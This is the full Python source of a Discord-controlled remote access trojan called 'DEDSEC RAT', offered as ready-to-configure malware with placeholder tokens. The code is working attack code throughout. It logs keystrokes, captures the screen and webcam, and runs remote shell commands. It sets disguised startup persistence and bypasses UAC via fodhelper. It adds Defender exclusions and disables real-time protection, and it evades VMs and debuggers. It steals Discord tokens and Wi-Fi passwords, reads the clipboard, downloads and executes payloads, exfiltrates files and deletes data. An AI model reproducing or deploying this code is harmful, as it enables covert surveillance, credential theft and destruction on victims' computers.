import discord
from discord.ext import commands
import random
import socket
import datetime
import os
import shutil
from discord import Embed, File
import requests
import ctypes
import base64
import urllib.request
import subprocess
import threading
import time
import re
import winreg as reg
import sys
import pyautogui
import cv2
import numpy as np
from PIL import Image
import psutil
import platform
import io
from ctypes import c_buffer, c_wchar_p, create_unicode_buffer, windll, wintypes
import json
import aiohttp
import asyncio
from pathlib import Path
import tempfile
from pynput import keyboard

BOT_TOKEN = "BOT_TOKEN_PLACEHOLDER"
GUILD_ID = "GUILD_ID_PLACEHOLDER"
OWNER_ID = "OWNER_ID_PLACEHOLDER"
ANTI_VM = ANTI_VM_PLACEHOLDER
ANTI_DEBUG = ANTI_DEBUG_PLACEHOLDER

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

active_sessions = {}
session_counter = 1
session_created = False

keylog_listener = None
keylog_buffer = []
keylog_lock = threading.Lock()
keylog_file = None

def on_press(key):
    global keylog_buffer
    try:
        char = key.char
        if char is None:
            char = f"[{key}]"
    except AttributeError:
        char = f"[{key}]"
    with keylog_lock:
        keylog_buffer.append(char)
        if len(keylog_buffer) >= 1000:
            flush_keylogs()

def flush_keylogs():
    global keylog_buffer
    if not keylog_file:
        return
    with keylog_lock:
        if keylog_buffer:
            try:
                with open(keylog_file, 'a', encoding='utf-8') as f:
                    f.write(''.join(keylog_buffer))
                keylog_buffer.clear()
            except:
                pass

def start_keylogger(log_path):
    global keylog_listener, keylog_file
    keylog_file = log_path
    keylog_listener = keyboard.Listener(on_press=on_press)
    keylog_listener.start()
    return True

def stop_keylogger():
    global keylog_listener
    if keylog_listener:
        flush_keylogs()
        keylog_listener.stop()
        keylog_listener = None
    return True

def dump_keylogs():
    if not keylog_file or not os.path.exists(keylog_file):
        return None
    try:
        with open(keylog_file, 'r', encoding='utf-8') as f:
            data = f.read()
        return data
    except:
        return None

def terminate_payload():
    try:
        current_pid = os.getpid()
        if getattr(sys, 'frozen', False):
            subprocess.Popen(f"taskkill /f /pid {current_pid}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            os._exit(0)
        return True
    except Exception:
        return False

def detect_vm():
    try:
        computer_info = platform.uname()
        pc_name = computer_info.node
        processor = str(platform.processor())
        vm_indicators = ["vbox", "virtual", "vmware", "qemu", "xen", "hyper-v", "kvm"]
        if any(indicator in processor.lower() or indicator in pc_name.lower() for indicator in vm_indicators):
            return True
        vm_processes = ["vboxservice.exe", "vmwaretray.exe", "vmwareuser.exe", "vmtoolsd.exe"]
        for process in psutil.process_iter(['name']):
            if process.info['name'].lower() in vm_processes:
                return True
        return False
    except Exception:
        return False

def detect_debugger():
    try:
        debug_processes = ["ollydbg.exe", "x64_dbg.exe", "ida64.exe", "windbg.exe", "immunitydebugger.exe"]
        for process in psutil.process_iter(['name']):
            if process.info['name'].lower() in debug_processes:
                return True
        return False
    except Exception:
        return False

def get_client_ip():
    try:
        response = requests.get("https://api.ipify.org", timeout=5)
        return response.text
    except Exception:
        return "Unknown IP"

def obfuscate_string(text):
    return f"||{text}||"

def is_admin():
    try:
        return os.getuid() == 0 if os.name != "nt" else ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def take_screenshot():
    try:
        screenshot = pyautogui.screenshot()
        screenshot_bytes = io.BytesIO()
        screenshot.save(screenshot_bytes, format='PNG')
        screenshot_bytes.seek(0)
        return screenshot_bytes
    except Exception:
        return None

def take_webcam_snapshot():
    try:
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        ret, frame = cap.read()
        cap.release()
        if ret:
            _, buffer = cv2.imencode('.jpg', frame)
            return io.BytesIO(buffer)
        return None
    except Exception:
        return None

def get_username():
    try:
        return os.getlogin()
    except Exception:
        return "Unknown"

def run_shell_command(command):
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout if result.returncode == 0 else result.stderr
    except subprocess.TimeoutExpired:
        return "Command timed out"
    except Exception as e:
        return f"Error: {str(e)}"

def set_startup():
    try:
        if getattr(sys, 'frozen', False):
            app_path = os.path.abspath(sys.executable)
            key_path = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
            with reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_SET_VALUE) as key:
                reg.SetValueEx(key, "WindowsUpdateService", 0, reg.REG_SZ, app_path)
            return True
        return False
    except Exception:
        return False

def cause_bsod():
    methods = ["NtRaiseHardError attempt", "Critical process termination attempt", "Memory corruption simulation"]
    try:
        try:
            ntdll = ctypes.windll.ntdll
            response = ctypes.c_ulong()
            ntdll.NtRaiseHardError(0xC0000218, 0, 0, None, 6, ctypes.byref(response))
        except Exception:
            pass
        try:
            subprocess.run("taskkill /f /im winlogon.exe 2>nul", shell=True)
        except Exception:
            pass
        return True, methods
    except Exception as e:
        return False, [f"BSOD failed: {str(e)}"]

def set_wallpaper_from_url_or_attachment(url=None, attachment_url=None):
    try:
        if url:
            response = requests.get(url, timeout=10)
            img_data = response.content
        elif attachment_url:
            response = requests.get(attachment_url, timeout=10)
            img_data = response.content
        else:
            return False
        temp_path = os.path.join(os.environ['TEMP'], "wallpaper.jpg")
        with open(temp_path, 'wb') as f:
            f.write(img_data)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, temp_path, 3)
        return True
    except Exception:
        return False

def add_defender_exclusions():
    if not is_admin():
        return False, ["Admin rights required"]
    paths = ["C:\\\\", os.path.expanduser("~")]
    results = []
    for path in paths:
        try:
            cmd = f'powershell -Command "Add-MpPreference -ExclusionPath \\"{path}\\""'
            subprocess.run(cmd, shell=True, capture_output=True)
            results.append(f"Added {path}")
        except Exception as e:
            results.append(f"Failed {path}: {e}")
    return len(results) > 0, results

def get_running_tasks():
    try:
        tasks = []
        for proc in psutil.process_iter(['name', 'pid', 'username']):
            try:
                tasks.append(f"{proc.info['name']} (PID: {proc.info['pid']})")
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
        return tasks
    except Exception as e:
        return [f"Error getting tasks: {str(e)}"]

def uac_bypass_fodhelper():
    try:
        if getattr(sys, 'frozen', False):
            current_exe = sys.executable
            new_path = os.path.join(os.environ['TEMP'], "WindowsUpdate.exe")
            shutil.copy2(current_exe, new_path)
            key_path = r"Software\\Classes\\ms-settings\\shell\\open\\command"
            try:
                with reg.CreateKey(reg.HKEY_CURRENT_USER, key_path) as key:
                    reg.SetValueEx(key, "", 0, reg.REG_SZ, new_path)
                    reg.SetValueEx(key, "DelegateExecute", 0, reg.REG_SZ, "")
            except:
                pass
            subprocess.Popen("fodhelper.exe", shell=True)
            time.sleep(3)
            try:
                reg.DeleteKey(reg.HKEY_CURRENT_USER, key_path)
            except:
                pass
            os._exit(0)
            return True
        return False
    except Exception:
        return False

def find_tokens():
    tokens = []
    paths = [
        Path(os.getenv('APPDATA')) / 'Discord/Local Storage/leveldb',
        Path(os.getenv('APPDATA')) / 'discordcanary/Local Storage/leveldb',
        Path(os.getenv('APPDATA')) / 'discordptb/Local Storage/leveldb',
        Path(os.getenv('APPDATA')) / 'Lightcord/Local Storage/leveldb',
        Path(os.getenv('LOCALAPPDATA')) / 'Google/Chrome/User Data/Default/Local Storage/leveldb',
        Path(os.getenv('APPDATA')) / 'Opera Software/Opera Stable/Local Storage/leveldb'
    ]
    regex = r'[a-zA-Z0-9_-]{23,28}\.[a-zA-Z0-9_-]{6,7}\.[a-zA-Z0-9_-]{27,}'
    for path in paths:
        if path.exists():
            for file in path.glob('*.ldb'):
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as content:
                        tokens.extend(re.findall(regex, content.read()))
                except Exception:
                    continue
            for file in path.glob('*.log'):
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as content:
                        tokens.extend(re.findall(regex, content.read()))
                except Exception:
                    continue
    return list(set(tokens))

async def get_user_info(token):
    headers = {'Authorization': token, 'Content-Type': 'application/json'}
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get('https://discord.com/api/v9/users/@me', headers=headers) as response:
                if response.status == 200:
                    return await response.json()
    except Exception:
        return None

def download_and_execute(url, filename=None):
    try:
        response = requests.get(url, timeout=30)
        if response.status_code != 200:
            return False, f"Download failed: HTTP {response.status_code}"
        if not filename:
            filename = url.split('/')[-1]
            if not filename or '.' not in filename:
                filename = "downloaded_file.exe"
        temp_dir = os.path.join(os.environ['TEMP'], "dedsec_downloads")
        os.makedirs(temp_dir, exist_ok=True)
        file_path = os.path.join(temp_dir, filename)
        with open(file_path, 'wb') as f:
            f.write(response.content)
        if filename.endswith(('.exe', '.bat', '.cmd', '.ps1')):
            subprocess.Popen(file_path, shell=True)
            return True, f"File downloaded and executed: {filename}"
        else:
            return True, f"File downloaded but not executed: {filename}"
    except Exception as e:
        return False, f"Error: {str(e)}"

def get_clipboard_text():
    try:
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        user32.OpenClipboard(0)
        try:
            if user32.IsClipboardFormatAvailable(1):
                handle = user32.GetClipboardData(1)
                if handle:
                    ptr = kernel32.GlobalLock(handle)
                    if ptr:
                        text = ctypes.c_char_p(ptr).value.decode('utf-8', errors='ignore')
                        kernel32.GlobalUnlock(handle)
                        return text
            return "[No text in clipboard]"
        finally:
            user32.CloseClipboard()
    except Exception as e:
        return f"Clipboard error: {str(e)}"

def disable_defender_realtime():
    if not is_admin():
        return False, "Admin rights required"
    try:
        cmd = 'powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"'
        subprocess.run(cmd, shell=True, capture_output=True)
        return True, "Real-time monitoring disabled"
    except Exception as e:
        return False, f"Failed: {str(e)}"

def get_wifi_passwords():
    try:
        profiles = subprocess.run("netsh wlan show profiles", shell=True, capture_output=True, text=True).stdout
        profile_names = re.findall(r"All User Profile\s*:\s*(.*)", profiles)
        result = []
        for name in profile_names:
            info = subprocess.run(f'netsh wlan show profile name="{name}" key=clear', shell=True, capture_output=True, text=True).stdout
            password = re.search(r"Key Content\s*:\s*(.*)", info)
            if password:
                result.append(f"{name} : {password.group(1)}")
            else:
                result.append(f"{name} : (no password or open)")
        return result if result else ["No Wi-Fi profiles found"]
    except Exception as e:
        return [f"Error retrieving Wi-Fi: {str(e)}"]

def get_system_info():
    info = []
    info.append(f"OS: {platform.system()} {platform.release()} {platform.version()}")
    info.append(f"Hostname: {platform.node()}")
    info.append(f"CPU: {platform.processor()} ({psutil.cpu_count(logical=True)} logical cores)")
    mem = psutil.virtual_memory()
    info.append(f"RAM: {mem.total // (1024**3)} GB total, {mem.available // (1024**3)} GB free")
    disks = []
    for part in psutil.disk_partitions():
        try:
            usage = psutil.disk_usage(part.mountpoint)
            disks.append(f"{part.device} ({part.mountpoint}) -> {usage.free // (1024**3)} GB free / {usage.total // (1024**3)} GB")
        except:
            disks.append(f"{part.device} ({part.mountpoint}) -> unavailable")
    info.append("Disks: " + " | ".join(disks))
    return "\n".join(info)

def get_network_info():
    info = []
    try:
        public_ip = requests.get("https://api.ipify.org", timeout=5).text
        info.append(f"Public IP: {public_ip}")
    except:
        info.append("Public IP: unknown")
    for iface, addrs in psutil.net_if_addrs().items():
        for addr in addrs:
            if addr.family == socket.AF_INET:
                info.append(f"{iface}: {addr.address}")
    conns = []
    for conn in psutil.net_connections(kind='inet'):
        if conn.status == 'ESTABLISHED':
            laddr = f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else "?"
            raddr = f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else "?"
            conns.append(f"{laddr} -> {raddr} (PID {conn.pid})")
    info.append("Established connections: " + (" | ".join(conns[:5]) if conns else "none"))
    return "\n".join(info)

def download_file_from_victim(file_path):
    if not os.path.exists(file_path):
        return None, f"File not found: {file_path}"
    if os.path.getsize(file_path) > 8 * 1024 * 1024:
        return None, "File too large (>8MB)"
    try:
        with open(file_path, 'rb') as f:
            data = io.BytesIO(f.read())
            data.seek(0)
            return data, os.path.basename(file_path)
    except Exception as e:
        return None, str(e)

def upload_file_to_victim(file_bytes, dest_path):
    try:
        dest_dir = os.path.dirname(dest_path)
        if dest_dir and not os.path.exists(dest_dir):
            os.makedirs(dest_dir, exist_ok=True)
        with open(dest_path, 'wb') as f:
            f.write(file_bytes)
        return True, f"File uploaded to {dest_path}"
    except Exception as e:
        return False, str(e)

def delete_path(path):
    try:
        if os.path.isfile(path):
            os.remove(path)
            return True, f"Deleted file: {path}"
        elif os.path.isdir(path):
            shutil.rmtree(path)
            return True, f"Deleted directory: {path}"
        else:
            return False, "Path does not exist"
    except Exception as e:
        return False, str(e)

def kill_process(identifier):
    try:
        if identifier.isdigit():
            pid = int(identifier)
            proc = psutil.Process(pid)
            proc.terminate()
            proc.wait(timeout=3)
            return True, f"Terminated PID {pid}"
        else:
            for proc in psutil.process_iter(['pid', 'name']):
                if proc.info['name'].lower() == identifier.lower():
                    proc.terminate()
                    proc.wait(timeout=3)
                    return True, f"Terminated process {identifier} (PID {proc.info['pid']})"
            return False, f"No process named '{identifier}' found"
    except Exception as e:
        return False, str(e)

async def create_session_channel(guild):
    global session_counter, session_created
    try:
        while True:
            channel_name = f"session-{session_counter}"
            existing_channel = discord.utils.get(guild.channels, name=channel_name)
            if not existing_channel:
                break
            session_counter += 1
        overwrites = {
            guild.default_role: discord.PermissionOverwrite(read_messages=False),
            guild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True),
            guild.get_member(int(OWNER_ID)): discord.PermissionOverwrite(read_messages=True, send_messages=True)
        }
        channel = await guild.create_text_channel(
            name=channel_name,
            topic=f"DEDSEC RAT - Session {session_counter}",
            overwrites=overwrites
        )
        session_created = True
        return channel, session_counter
    except Exception:
        return None, session_counter

async def auto_create_session(guild):
    global session_counter
    try:
        channel, session_num = await create_session_channel(guild)
        if not channel:
            return None
        ip = get_client_ip()
        admin_status = is_admin()
        username = get_username()
        vm_detected = detect_vm() if ANTI_VM else False
        debug_detected = detect_debugger() if ANTI_DEBUG else False
        session_id = str(session_num)
        active_sessions[session_id] = {
            "ip": ip,
            "admin": admin_status,
            "time": datetime.datetime.utcnow(),
            "name": f"blackhat_{session_id}",
            "username": username,
            "channel_id": channel.id,
            "vm_detected": vm_detected,
            "debug_detected": debug_detected
        }
        embed = Embed(
            title=" New Session Connected!",
            description=f"DEDSEC RAT - Session {session_id}",
            color=0xFF0000,
            timestamp=datetime.datetime.utcnow()
        )
        embed.add_field(name=" Client IP", value=obfuscate_string(ip), inline=True)
        embed.add_field(name=" Username", value=obfuscate_string(username), inline=True)
        embed.add_field(name=" Connection Time", value=datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S"), inline=True)
        embed.add_field(name=" Admin Status", value="" if admin_status else "", inline=True)
        embed.add_field(name=" Channel", value=channel.mention, inline=True)
        embed.add_field(name=" OS", value=f"{platform.system()} {platform.release()}", inline=True)
        if ANTI_VM:
            embed.add_field(name=" VM Detected", value="" if vm_detected else "", inline=True)
        if ANTI_DEBUG:
            embed.add_field(name=" Debugger Detected", value="" if debug_detected else "", inline=True)
        embed.set_footer(text="DEDSEC RAT | Powered by @CODEX17")
        await channel.send(embed=embed)
        session_counter += 1
        return channel
    except Exception:
        return None

@bot.event
async def on_ready():
    print(f"Connected as {bot.user}")
    guild = bot.get_guild(int(GUILD_ID))
    if not guild:
        print("Error: Guild not found!")
        return
    if not guild.me.guild_permissions.manage_channels:
        print("Error: Bot needs 'Manage Channels' permission!")
        return
    print("Creating session channel...")
    channel = await auto_create_session(guild)
    if channel:
        print(f"Session created successfully! Channel: {channel.name}")
    else:
        print("Failed to create session channel!")

@bot.event
async def on_message(message):
    if message.author == bot.user:
        return
    if message.channel.name.startswith('session-'):
        session_num = message.channel.name.replace('session-', '')
        if session_num in active_sessions:
            await bot.process_commands(message)
        else:
            await message.channel.send(" Session not found or inactive!")
    elif isinstance(message.channel, discord.DMChannel) and str(message.author.id) == OWNER_ID:
        await bot.process_commands(message)

async def check_permissions(ctx):
    if str(ctx.author.id) != OWNER_ID:
        embed = Embed(title=" Access Denied", description="Only the owner can use this command!", color=0xFF0000)
        await ctx.send(embed=embed)
        return False
    if not ctx.channel.name.startswith('session-'):
        embed = Embed(title=" Wrong Channel", description="This command can only be used in session channels!", color=0xFF0000)
        await ctx.send(embed=embed)
        return False
    return True

@bot.command(name="help")
async def custom_help(ctx):
    if not await check_permissions(ctx):
        return
    embed = Embed(title=" DEDSEC RAT Commands (Extended)", description="Use in session channels only", color=0x00FF00)
    cmds = [
        ("!close", "Kill session"), ("!uacbypass", "UAC bypass"), ("!ss", "Screenshot"),
        ("!wb", "Webcam"), ("!shell <cmd>", "Shell"), ("!startup", "Persistence"),
        ("!bsod", "BSOD"), ("!taskshow", "Processes"), ("!wdexclusion", "Defender exclusions"),
        ("!wallpaper [url]", "Set wallpaper"), ("!upload <url>", "Download & exec"),
        ("!grab", "Discord tokens"), ("!keylog_start", "Start keylogger"), ("!keylog_stop", "Stop keylogger"),
        ("!keylog_dump", "Dump keystrokes"), ("!clipboard", "Get clipboard"), ("!download <path>", "Download file from victim"),
        ("!upload_file", "Upload file to victim (with attachment)"), ("!delete <path>", "Delete file/folder"),
        ("!process_kill <pid/name>", "Kill process"), ("!sysinfo", "System info"),
        ("!network", "Network info"), ("!wifi", "Wi-Fi passwords"), ("!disable_av", "Disable Defender realtime")
    ]
    for cmd, desc in cmds:
        embed.add_field(name=cmd, value=desc, inline=False)
    embed.set_footer(text="DEDSEC RAT | Powered by @CODEX17")
    await ctx.send(embed=embed)

@bot.command(name="close")
async def close_session(ctx):
    if not await check_permissions(ctx): return
    session_id = ctx.channel.name.replace('session-', '')
    if session_id in active_sessions: del active_sessions[session_id]
    await ctx.channel.delete()
    terminate_payload()

@bot.command(name="uacbypass")
async def uacbypass_command(ctx):
    if not await check_permissions(ctx): return
    success = uac_bypass_fodhelper()
    embed = Embed(title=" UAC Bypass", color=0x00FF00 if success else 0xFF0000)
    embed.add_field(name="Status", value=" Success" if success else " Failed", inline=False)
    await ctx.send(embed=embed)

@bot.command(name="ss")
async def screenshot_command(ctx):
    if not await check_permissions(ctx): return
    data = take_screenshot()
    if data: await ctx.send(file=File(data, "screenshot.png"))
    else: await ctx.send(" Screenshot failed")

@bot.command(name="wb")
async def webcam_command(ctx):
    if not await check_permissions(ctx): return
    data = take_webcam_snapshot()
    if data: await ctx.send(file=File(data, "webcam.jpg"))
    else: await ctx.send(" Webcam failed")

@bot.command(name="shell")
async def shell_command(ctx, *, command):
    if not await check_permissions(ctx): return
    out = run_shell_command(command)
    if len(out) > 1900: out = out[:1900] + "..."
    await ctx.send(f"```\n{out}\n```")

@bot.command(name="startup")
async def startup_command(ctx):
    if not await check_permissions(ctx): return
    success = set_startup()
    embed = Embed(title=" Startup Persistence", color=0x00FF00 if success else 0xFF0000)
    embed.add_field(name="Status", value=" Configured" if success else " Failed", inline=False)
    await ctx.send(embed=embed)

@bot.command(name="bsod")
async def bsod_command(ctx):
    if not await check_permissions(ctx): return
    success, methods = cause_bsod()
    embed = Embed(title=" BSOD Trigger", color=0x00FF00 if success else 0xFF0000)
    embed.add_field(name="Status", value=" Initiated" if success else " Failed", inline=False)
    embed.add_field(name="Methods", value="\n".join(methods), inline=False)
    await ctx.send(embed=embed)

@bot.command(name="taskshow")
async def taskshow_command(ctx):
    if not await check_permissions(ctx): return
    tasks = get_running_tasks()
    out = "\n".join(tasks[:30])
    await ctx.send(f"**Running Processes**\n```\n{out}\n```")

@bot.command(name="wdexclusion")
async def wdexclusion_command(ctx):
    if not await check_permissions(ctx): return
    sess = ctx.channel.name.replace('session-', '')
    if not active_sessions.get(sess, {}).get("admin", False):
        await ctx.send(" Admin rights required")
        return
    success, results = add_defender_exclusions()
    await ctx.send(f"{'' if success else ''} " + "\n".join(results))

@bot.command(name="wallpaper")
async def wallpaper_command(ctx, url=None):
    if not await check_permissions(ctx): return
    att = ctx.message.attachments[0].url if ctx.message.attachments else None
    if not url and not att:
        await ctx.send("Usage: !wallpaper <url> or attach an image")
        return
    success = set_wallpaper_from_url_or_attachment(url, att)
    await ctx.send(" Wallpaper set" if success else " Failed")

@bot.command(name="upload")
async def upload_command(ctx, url, filename=None):
    if not await check_permissions(ctx): return
    success, msg = download_and_execute(url, filename)
    await ctx.send(f"{'' if success else ''} {msg}")

@bot.command(name="grab")
async def grab_command(ctx):
    if not await check_permissions(ctx): return
    await ctx.send(" Grabbing Discord tokens...")
    tokens = find_tokens()
    count = 0
    for token in tokens:
        info = await get_user_info(token)
        if info:
            count += 1
            await ctx.send(f"Token: ||{token}||\nUser: {info.get('username')}#{info.get('discriminator')}")
            await asyncio.sleep(1)
    await ctx.send(f" Done. {count} valid tokens found.")

@bot.command(name="keylog_start")
async def keylog_start(ctx):
    if not await check_permissions(ctx): return
    if keylog_listener and keylog_listener.running:
        await ctx.send("Keylogger already running.")
        return
    log_path = os.path.join(os.environ['TEMP'], "windows_logs.txt")
    if start_keylogger(log_path):
        await ctx.send(f" Keylogger started. Logs saved to `{log_path}`")
    else:
        await ctx.send(" Failed to start keylogger")

@bot.command(name="keylog_stop")
async def keylog_stop(ctx):
    if not await check_permissions(ctx): return
    if not keylog_listener or not keylog_listener.running:
        await ctx.send("Keylogger not running.")
        return
    stop_keylogger()
    await ctx.send(" Keylogger stopped.")

@bot.command(name="keylog_dump")
async def keylog_dump(ctx):
    if not await check_permissions(ctx): return
    if keylog_listener and keylog_listener.running:
        await ctx.send("Please stop keylogger first with `!keylog_stop`")
        return
    data = dump_keylogs()
    if data:
        if len(data) > 1900: data = data[:1900] + "..."
        await ctx.send(f"```\n{data}\n```")
    else:
        await ctx.send("No keystrokes captured yet.")

@bot.command(name="clipboard")
async def clipboard_command(ctx):
    if not await check_permissions(ctx): return
    text = get_clipboard_text()
    await ctx.send(f"**Clipboard content:**\n```\n{text}\n```")

@bot.command(name="download")
async def download_command(ctx, path: str):
    if not await check_permissions(ctx): return
    data, fname = download_file_from_victim(path)
    if data:
        await ctx.send(file=discord.File(data, filename=fname))
    else:
        await ctx.send(f" Download failed: {fname}")

@bot.command(name="upload_file")
async def upload_file_command(ctx):
    if not await check_permissions(ctx): return
    if not ctx.message.attachments:
        await ctx.send("Please attach a file and then send the destination path (full path) in the next message within 30 seconds.")
        return
    await ctx.send("Send the full destination path (e.g., `C:\\\\Users\\\\Public\\\\file.exe`) now:")
    def check(m):
        return m.author == ctx.author and m.channel == ctx.channel
    try:
        msg = await bot.wait_for('message', timeout=30.0, check=check)
        dest = msg.content.strip()
    except asyncio.TimeoutError:
        await ctx.send(" Timeout. Upload cancelled.")
        return
    att = ctx.message.attachments[0]
    file_bytes = await att.read()
    success, msg = upload_file_to_victim(file_bytes, dest)
    await ctx.send(f"{'' if success else ''} {msg}")

@bot.command(name="delete")
async def delete_command(ctx, path: str):
    if not await check_permissions(ctx): return
    success, msg = delete_path(path)
    await ctx.send(f"{'' if success else ''} {msg}")

@bot.command(name="process_kill")
async def process_kill_command(ctx, identifier: str):
    if not await check_permissions(ctx): return
    success, msg = kill_process(identifier)
    await ctx.send(f"{'' if success else ''} {msg}")

@bot.command(name="sysinfo")
async def sysinfo_command(ctx):
    if not await check_permissions(ctx): return
    info = get_system_info()
    await ctx.send(f"**System Information**\n```\n{info}\n```")

@bot.command(name="network")
async def network_command(ctx):
    if not await check_permissions(ctx): return
    info = get_network_info()
    await ctx.send(f"**Network Information**\n```\n{info}\n```")

@bot.command(name="wifi")
async def wifi_command(ctx):
    if not await check_permissions(ctx): return
    passwords = get_wifi_passwords()
    out = "\n".join(passwords)
    if len(out) > 1900: out = out[:1900] + "..."
    await ctx.send(f"**Wi-Fi Profiles**\n```\n{out}\n```")

@bot.command(name="disable_av")
async def disable_av_command(ctx):
    if not await check_permissions(ctx): return
    success, msg = disable_defender_realtime()
    await ctx.send(f"{'' if success else ''} {msg}")

async def main():
    await bot.start(BOT_TOKEN)

if __name__ == "__main__":
    asyncio.run(main())